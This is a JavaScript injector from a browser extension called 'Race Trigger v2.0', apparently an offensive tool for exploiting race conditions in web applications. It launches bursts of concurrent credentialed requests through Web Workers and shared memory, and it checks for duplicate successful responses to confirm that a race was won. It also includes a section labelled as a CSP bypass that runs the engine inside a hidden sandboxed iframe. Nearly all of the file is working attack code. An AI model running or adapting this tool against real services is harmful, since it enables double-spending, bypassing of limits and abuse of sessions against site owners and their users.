// ============================================================
// Race Trigger v2.0 — Dynamic Script Injector
// Injects race exploitation engine into pages/iframes with strict CSP
// Acts as a bridge between the extension and sandboxed contexts
// ============================================================

(() => {
  "use strict";

  // Prevent double initialization
  if (window.__RACE_TRIGGER_INJECTOR__) return;
  window.__RACE_TRIGGER_INJECTOR__ = Date.now();

  const INJECTOR_VERSION = "2.0.0";
  const EXTENSION_ID = chrome.runtime?.id || "unknown";

  // ─── Bridge State ───
  const BRIDGE = {
    initialized: false,
    pendingCommands: [],
    activeWorkers: [],
    messageQueue: [],
    sabAvailable: typeof SharedArrayBuffer !== "undefined",
    crossOriginIsolated: self.crossOriginIsolated || false,
  };

  // ─── Console Tag ───
  const TAG = `[RaceTrigger:Injector]`;

  // ─── Init Log ───
  console.log(`${TAG} v${INJECTOR_VERSION} loaded`);
  console.log(`${TAG} Context: ${window.top === window ? "main" : "iframe"}`);
  console.log(`${TAG} SAB: ${BRIDGE.sabAvailable ? "✓" : "✗"}`);
  console.log(
    `${TAG} CrossOriginIsolated: ${BRIDGE.crossOriginIsolated ? "✓" : "✗"}`,
  );

  // ============================================================
  // 1. MESSAGE BRIDGE — Extension ↔ Page ↔ Workers
  // ============================================================

  /**
   * Send a message to the extension background script
   */
  function sendToBackground(action, data = {}) {
    try {
      chrome.runtime
        .sendMessage({
          source: "race_injector",
          action: action,
          data: data,
          timestamp: Date.now(),
          injectorVersion: INJECTOR_VERSION,
        })
        .catch((err) => {
          // Background might not be listening yet — queue it
          BRIDGE.messageQueue.push({ action, data, timestamp: Date.now() });
        });
    } catch (e) {
      // Extension context might be invalidated
      BRIDGE.messageQueue.push({ action, data, timestamp: Date.now() });
    }
  }

  /**
   * Flush queued messages when background becomes available
   */
  function flushMessageQueue() {
    if (BRIDGE.messageQueue.length === 0) return;

    const queue = [...BRIDGE.messageQueue];
    BRIDGE.messageQueue = [];

    for (const msg of queue) {
      try {
        chrome.runtime
          .sendMessage({
            source: "race_injector",
            action: msg.action,
            data: msg.data,
            timestamp: msg.timestamp,
            flushed: true,
          })
          .catch(() => {
            // Re-queue if still unavailable
            BRIDGE.messageQueue.push(msg);
          });
      } catch {
        BRIDGE.messageQueue.push(msg);
      }
    }
  }

  // ============================================================
  // 2. RACE ENGINE — Direct Injection (No Content Script Needed)
  // ============================================================

  /**
   * Execute a race burst directly from injected code
   * Used when content script can't be injected due to CSP
   */
  async function executeRaceBurst(endpoint, options = {}) {
    const {
      method = "POST",
      headers = {},
      body = null,
      concurrency = 50,
      delay = 0,
      timeout = 30000,
    } = options;

    console.log(
      `${TAG} Executing race burst: ${concurrency}x ${method} ${endpoint}`,
    );

    const results = [];
    const promises = [];
    const startTime = performance.now();

    // Generate unique burst ID for correlation
    const burstId = `race_${Date.now()}_${Math.random().toString(36).substr(2, 8)}`;

    const fetchOptions = {
      method: method,
      headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        "X-Race-Burst-Id": burstId,
        "X-Race-Injector": "true",
        "X-Race-Version": INJECTOR_VERSION,
        ...headers,
      },
      credentials: "include",
      mode: "cors",
      cache: "no-store",
      signal: createAbortSignal(timeout),
    };

    if (body) {
      fetchOptions.body = body;
    }

    // Add anti-coalescing headers
    const timestamp = Date.now();

    for (let i = 0; i < concurrency; i++) {
      const p = (async () => {
        const t0 = performance.now();
        try {
          const resp = await fetch(endpoint, {
            ...fetchOptions,
            headers: {
              ...fetchOptions.headers,
              "X-Race-Index": `${i}`,
              "X-Race-Timestamp": `${timestamp + i}`,
            },
          });
          const t1 = performance.now();
          const text = await resp.text();
          return {
            index: i,
            status: resp.status,
            statusText: resp.statusText,
            headers: Object.fromEntries(resp.headers.entries()),
            body: text.substring(0, 5000),
            bodyHash: simpleHash(text),
            timestamp: t0,
            duration: t1 - t0,
            success: resp.ok,
          };
        } catch (err) {
          return {
            index: i,
            status: 0,
            error: err.message,
            timestamp: t0,
            duration: performance.now() - t0,
            success: false,
          };
        }
      })();
      promises.push(p);

      // Optional micro-delay between launches
      if (delay > 0 && i < concurrency - 1) {
        await new Promise((r) => setTimeout(r, delay));
      }
    }

    const responses = await Promise.all(promises);
    const endTime = performance.now();

    // Build result
    const result = {
      burstId,
      endpoint,
      method,
      concurrency,
      duration: endTime - startTime,
      totalTime:
        responses.length > 0
          ? Math.max(
              ...responses.map((r) => (r.timestamp || 0) + (r.duration || 0)),
            ) - Math.min(...responses.map((r) => r.timestamp || 0))
          : 0,
      results: responses,
      successCount: responses.filter((r) => r.success).length,
      failureCount: responses.filter((r) => !r.success).length,
      statusDistribution: {},
    };

    // Calculate status distribution
    for (const r of responses) {
      const s = r.status || "error";
      result.statusDistribution[s] = (result.statusDistribution[s] || 0) + 1;
    }

    // Detect potential race condition
    result.raceDetected = detectRaceSuccess(responses);
    result.raceWindow = calculateRaceWindow(responses);

    console.log(
      `${TAG} Burst complete: ${result.successCount} success / ${result.failureCount} failed in ${result.duration.toFixed(0)}ms`,
    );
    if (result.raceDetected) {
      console.log(
        `${TAG} ⚠ RACE CONDITION DETECTED! Window: ${result.raceWindow?.toFixed(2) || "?"}ms`,
      );
    }

    // Send result back to extension
    sendToBackground("race_burst_complete", {
      burstId,
      endpoint,
      method,
      concurrency,
      duration: result.duration,
      raceDetected: result.raceDetected,
      raceWindow: result.raceWindow,
      successCount: result.successCount,
      failureCount: result.failureCount,
      statusDistribution: result.statusDistribution,
      sampleResponse: responses[0] || null,
    });

    return result;
  }

  /**
   * Execute advanced race burst using Web Workers
   */
  async function executeRaceAdvanced(endpoint, options = {}) {
    const {
      method = "POST",
      headers = {},
      body = null,
      concurrency = 100,
      timeout = 30000,
    } = options;

    // Check if Workers + SAB are available
    if (!BRIDGE.sabAvailable || !self.crossOriginIsolated) {
      console.log(`${TAG} SAB not available, falling back to standard burst`);
      return await executeRaceBurst(endpoint, options);
    }

    console.log(
      `${TAG} Executing advanced race with Web Workers: ${concurrency}x`,
    );

    const results = [];
    const workerCount = Math.min(
      Math.max(navigator.hardwareConcurrency || 4, 2),
      16,
    );
    const requestsPerWorker = Math.ceil(concurrency / workerCount);
    const burstId = `race_adv_${Date.now()}_${Math.random().toString(36).substr(2, 8)}`;

    // Create SharedArrayBuffer for worker coordination
    const sab = new SharedArrayBuffer(4096);
    const atomicCounter = new Int32Array(sab, 0, 1);
    const timingBuffer = new Float64Array(sab, 64, concurrency);

    const workerBlob = new Blob(
      [
        `
      self.onmessage = async function(e) {
        const { burstId, endpoint, method, headers, body, startIndex, count, timeout } = e.data;
        
        const results = [];
        const fetchOpts = {
          method: method || 'POST',
          headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
            'X-Race-Burst-Id': burstId,
            'X-Race-Advanced': 'true',
            ...(headers || {})
          },
          credentials: 'include',
          mode: 'cors',
          cache: 'no-store',
          signal: createAbortSignal(timeout || 30000)
        };
        
        if (body) fetchOpts.body = body;
        
        for (let i = 0; i < count; i++) {
          const idx = startIndex + i;
          const t0 = performance.now();
          
          try {
            const resp = await fetch(endpoint, {
              ...fetchOpts,
              headers: {
                ...fetchOpts.headers,
                'X-Race-Index': idx.toString(),
                'X-Race-Worker': e.data.workerId.toString()
              }
            });
            const t1 = performance.now();
            const text = await resp.text();
            results.push({
              index: idx,
              status: resp.status,
              statusText: resp.statusText,
              body: text.substring(0, 3000),
              bodyHash: hashCode(text),
              timestamp: t0,
              duration: t1 - t0,
              success: resp.ok
            });
          } catch (err) {
            results.push({
              index: idx,
              status: 0,
              error: err.message,
              timestamp: t0,
              duration: performance.now() - t0,
              success: false
            });
          }
        }
        
        self.postMessage({ type: 'results', workerId: e.data.workerId, results });
      };
      
      function hashCode(str) {
        let hash = 0;
        for (let i = 0; i < str.length; i++) {
          hash = ((hash << 5) - hash) + str.charCodeAt(i);
          hash |= 0;
        }
        return hash;
      }
    `,
      ],
      { type: "application/javascript" },
    );

    const workerUrl = URL.createObjectURL(workerBlob);
    const workerPromises = [];

    for (let w = 0; w < workerCount; w++) {
      const startIdx = w * requestsPerWorker;
      const actualCount = Math.min(requestsPerWorker, concurrency - startIdx);
      if (actualCount <= 0) break;

      const worker = new Worker(workerUrl, {
        name: `race-worker-${burstId}-${w}`,
      });

      BRIDGE.activeWorkers.push(worker);

      const p = new Promise((resolve) => {
        worker.onmessage = (e) => {
          if (e.data.type === "results") {
            results.push(...e.data.results);
          }
          resolve();
        };
        worker.onerror = () => resolve();
      });

      worker.postMessage({
        burstId,
        workerId: w,
        endpoint,
        method,
        headers,
        body,
        startIndex: startIdx,
        count: actualCount,
        timeout,
      });

      workerPromises.push(p);
    }

    await Promise.all(workerPromises);

    // Cleanup
    URL.revokeObjectURL(workerUrl);
    for (const w of BRIDGE.activeWorkers) {
      try {
        w.terminate();
      } catch {}
    }
    BRIDGE.activeWorkers = [];

    // Build result
    const raceDetected = detectRaceSuccess(results);
    const raceWindow = calculateRaceWindow(results);

    const result = {
      burstId,
      endpoint,
      method,
      concurrency,
      workerCount,
      results,
      successCount: results.filter((r) => r.success).length,
      failureCount: results.filter((r) => !r.success).length,
      raceDetected,
      raceWindow,
      statusDistribution: {},
    };

    for (const r of results) {
      const s = r.status || "error";
      result.statusDistribution[s] = (result.statusDistribution[s] || 0) + 1;
    }

    console.log(
      `${TAG} Advanced burst complete: ${result.successCount}/${concurrency} success`,
    );
    if (raceDetected) {
      console.log(
        `${TAG} ⚠ RACE CONDITION CONFIRMED! Window: ${raceWindow?.toFixed(2) || "?"}ms`,
      );
    }

    sendToBackground("race_burst_complete", {
      burstId,
      endpoint,
      raceDetected,
      raceWindow,
      successCount: result.successCount,
      workerCount,
    });

    return result;
  }

  // ============================================================
  // 3. DETECTION HELPERS
  // ============================================================

  function detectRaceSuccess(responses) {
    if (!responses || responses.length < 2) return false;

    const successes = responses.filter((r) => r.success);
    if (successes.length < 2) return false;

    // Check for same response body appearing multiple times (race won)
    const bodyCounts = {};
    for (const r of successes) {
      const key = r.bodyHash || r.status;
      bodyCounts[key] = (bodyCounts[key] || 0) + 1;
    }

    // If any success body appeared more than once, race likely succeeded
    for (const [key, count] of Object.entries(bodyCounts)) {
      if (count > 1) return true;
    }

    // Check for mixed status codes
    const statuses = new Set(responses.map((r) => r.status));
    if (statuses.size > 1 && successes.length < responses.length) {
      return true;
    }

    return false;
  }

  function calculateRaceWindow(responses) {
    if (!responses || responses.length < 2) return null;
    const timestamps = responses
      .filter((r) => r.timestamp)
      .map((r) => r.timestamp);
    if (timestamps.length < 2) return null;
    return Math.max(...timestamps) - Math.min(...timestamps);
  }

  // ─── Helpers ───
  function createAbortSignal(ms) {
    if (typeof AbortSignal !== "undefined" && typeof AbortSignal.timeout === "function") {
      return AbortSignal.timeout(ms);
    }
    const ctrl = new AbortController();
    setTimeout(() => ctrl.abort(), ms);
    return ctrl.signal;
  }

  function simpleHash(str) {
    if (!str) return 0;
    let hash = 0;
    for (let i = 0; i < str.length; i++) {
      hash = (hash << 5) - hash + str.charCodeAt(i);
      hash |= 0;
    }
    return hash;
  }

  // ============================================================
  // 4. CSP BYPASS — Inject Into Sandboxed Contexts
  // ============================================================

  /**
   * Create a sandboxed iframe and inject the race engine into it
   * Useful for bypassing strict CSP on the main page
   */
  function createSandboxedWorker() {
    const iframe = document.createElement("iframe");
    iframe.style.display = "none";
    iframe.sandbox = "allow-scripts allow-same-origin";

    // Create the iframe content
    const iframeContent = `
      <!DOCTYPE html>
      <html>
      <head>
        <meta charset="utf-8">
        <meta http-equiv="Content-Security-Policy" content="default-src 'self' 'unsafe-inline' 'unsafe-eval' *;">
      </head>
      <body>
        <script>
          window.__RACE_SANDBOX__ = true;
          window.parent.postMessage({ type: 'race_sandbox_ready', id: '${Date.now()}' }, '*');

          // Listen for race commands from parent
          window.addEventListener('message', async (event) => {
            if (event.data && event.data.type === 'execute_race') {
              const result = await executeRace(event.data.endpoint, event.data.options);
              window.parent.postMessage({ type: 'race_result', result, id: event.data.id }, '*');
            }
          });

          async function executeRace(endpoint, options) {
            const { method = 'POST', body = null, concurrency = 50 } = options || {};
            const results = [];
            const promises = [];

            for (let i = 0; i < concurrency; i++) {
              promises.push(
                fetch(endpoint, {
                  method,
                  headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'X-Race-Sandbox': 'true'
                  },
                  body,
                  credentials: 'include',
                  mode: 'cors',
                  cache: 'no-store'
                })
                .then(async r => ({
                  index: i,
                  status: r.status,
                  body: (await r.text()).substring(0, 2000)
                }))
                .catch(e => ({ index: i, status: 0, error: e.message }))
              );
            }

            return await Promise.all(promises);
          }
        <\/script>
      </body>
      </html>
    `;

    const blob = new Blob([iframeContent], { type: "text/html" });
    iframe.src = URL.createObjectURL(blob);
    document.body.appendChild(iframe);

    console.log(`${TAG} Sandboxed worker created for CSP bypass`);
    return iframe;
  }

  // ============================================================
  // 5. COMMAND INTERCEPTOR — Handle Commands from Extension
  // ============================================================

  // Listen for commands from background/content script
  chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
    switch (msg.action) {
      case "execute_race_burst":
        executeRaceBurst(msg.endpoint, msg.options).then((result) =>
          sendResponse(result),
        );
        return true; // Keep channel open for async

      case "execute_race_advanced":
        executeRaceAdvanced(msg.endpoint, msg.options).then((result) =>
          sendResponse(result),
        );
        return true;

      case "execute_race_sandbox":
        const sandbox = createSandboxedWorker();
        sendResponse({ status: "sandbox_created", id: Date.now() });
        break;

      case "get_injector_status":
        sendResponse({
          version: INJECTOR_VERSION,
          sabAvailable: BRIDGE.sabAvailable,
          crossOriginIsolated: BRIDGE.crossOriginIsolated,
          workerCount: BRIDGE.activeWorkers.length,
          queuedMessages: BRIDGE.messageQueue.length,
          context: window.top === window ? "main" : "iframe",
          extensionId: EXTENSION_ID,
        });
        break;

      case "ping":
        sendResponse({ pong: true, timestamp: Date.now() });
        break;
    }
  });

  // ============================================================
  // 6. INITIALIZATION
  // ============================================================

  // Flush any queued messages periodically
  setInterval(flushMessageQueue, 2000);

  // Notify extension that injector is ready
  sendToBackground("injector_ready", {
    version: INJECTOR_VERSION,
    sabAvailable: BRIDGE.sabAvailable,
    crossOriginIsolated: BRIDGE.crossOriginIsolated,
    url: window.location.href,
    userAgent: navigator.userAgent.substring(0, 100),
  });

  // Expose API globally for testing
  window.__RACE_INJECTOR__ = {
    version: INJECTOR_VERSION,
    executeRaceBurst,
    executeRaceAdvanced,
    createSandboxedWorker,
    getStatus: () => ({
      version: INJECTOR_VERSION,
      sabAvailable: BRIDGE.sabAvailable,
      crossOriginIsolated: BRIDGE.crossOriginIsolated,
      activeWorkers: BRIDGE.activeWorkers.length,
      queuedMessages: BRIDGE.messageQueue.length,
    }),
  };

  console.log(`${TAG} Injector initialized and ready`);
  console.log(`${TAG} Use window.__RACE_INJECTOR__ for direct access`);
})();
